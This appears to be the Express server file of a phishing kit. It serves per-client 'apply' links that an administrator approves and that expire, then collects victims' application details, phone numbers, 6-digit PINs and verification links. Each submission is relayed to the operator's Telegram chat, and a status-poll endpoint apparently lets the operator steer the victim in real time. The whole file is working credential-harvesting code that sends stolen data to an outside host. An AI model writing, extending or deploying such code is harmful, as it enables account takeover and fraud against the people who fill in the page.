// server.js
require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const telegram = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname)));

// Auto-detect Render or Railway
const EXTERNAL_URL = process.env.RENDER_EXTERNAL_URL
    || (process.env.RAILWAY_PUBLIC_DOMAIN ? `https://${process.env.RAILWAY_PUBLIC_DOMAIN}` : null);

// --- SERVE WEBSITE ---
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));

app.get('/apply/:clientId', async (req, res) => {
    try {
        const client = await db.getClient(req.params.clientId);
        if (!client || client.status !== 'APPROVED') {
            return res.send("<h1 style='text-align:center; margin-top:50px;'>This link is invalid or not yet approved.</h1>");
        }
        if (client.expiresAt && new Date() > new Date(client.expiresAt)) {
            return res.send("<h2 style='text-align:center; margin-top:50px; color:red;'>⏰ This link has expired. Please contact the administrator to renew.</h2>");
        }
        res.sendFile(path.join(__dirname, 'index.html'));
    } catch (error) {
        res.status(500).send("Server Error");
    }
});

// --- START APPLICATION ---
app.post('/api/apply', async (req, res) => {
    try {
        const sessionId = Date.now().toString() + Math.floor(Math.random() * 1000).toString();
        const { clientId, ...data } = req.body || {};

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (clientId) {
            const client = await db.getClient(clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.createSession(sessionId, clientId || "default_client", data);

        if (targetChatId) {
            try {
                await telegram.sendApplicationToTelegram(targetChatId, sessionId, data);
            } catch (err) {
                console.log("❌ Telegram Error (apply):", err.message);
            }
        }

        res.json({ success: true, sessionId });
    } catch (error) {
        console.log("❌ 500 ERROR IN /api/apply:", error);
        res.status(500).json({ success: false, error: error.message });
    }
});

// --- LOGIN (6-DIGIT PIN) ---
app.post('/api/login', async (req, res) => {
    try {
        const { sessionId, phone, pin } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.updateSessionData(sessionId, { status: 'PENDING_PIN', phone, pin });

        if (targetChatId) {
            try {
                await telegram.sendPinToTelegram(targetChatId, sessionId, { phone, pin });
            } catch (err) {
                console.log("❌ Telegram Error (login):", err.message);
            }
        }

        res.json({ success: true });
    } catch (error) {
        console.log("❌ 500 ERROR IN /api/login:", error);
        res.status(500).json({ success: false, error: error.message });
    }
});

// --- LINK VERIFICATION (30s on frontend) ---
app.post('/api/link', async (req, res) => {
    try {
        const { sessionId, verificationLink } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.updateSessionData(sessionId, {
            status: 'PENDING_LINK',
            verificationLink
        });

        if (targetChatId) {
            try {
                await telegram.sendLinkToTelegram(targetChatId, sessionId, {
                    phone: session.phone,
                    verificationLink
                });
            } catch (err) {
                console.log("❌ Telegram Error (link):", err.message);
            }
        }

        res.json({ success: true });
    } catch (error) {
        console.log("❌ 500 ERROR IN /api/link:", error);
        res.status(500).json({ success: false, error: error.message });
    }
});

// --- STATUS POLL ---
app.get('/api/status/:sessionId', async (req, res) => {
    const session = await db.getSession(req.params.sessionId);
    if (!session) return res.status(404).json({ error: "Session not found" });
    res.json({ status: session.status });
});

// --- CRASH-PROOF WEBHOOK ---
app.post('/webhook', (req, res) => {
    try {
        telegram.processUpdate(req.body);
    } catch (err) {
        console.error("Webhook error caught safely:", err.message);
    }
    res.sendStatus(200);
});

// --- START SERVER ---
const PORT = process.env.PORT || 3000;
app.listen(PORT, async () => {
    console.log(`Server running at http://localhost:${PORT}`);

    if (EXTERNAL_URL) {
        const webhookUrl = `${EXTERNAL_URL}/webhook`;
        try {
            await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/setWebhook?url=${webhookUrl}`);
            console.log(`✅ Webhook set to: ${webhookUrl}`);
        } catch (error) {
            console.error("❌ Webhook error:", error.message);
        }
    } else {
        telegram.startPolling();
    }
});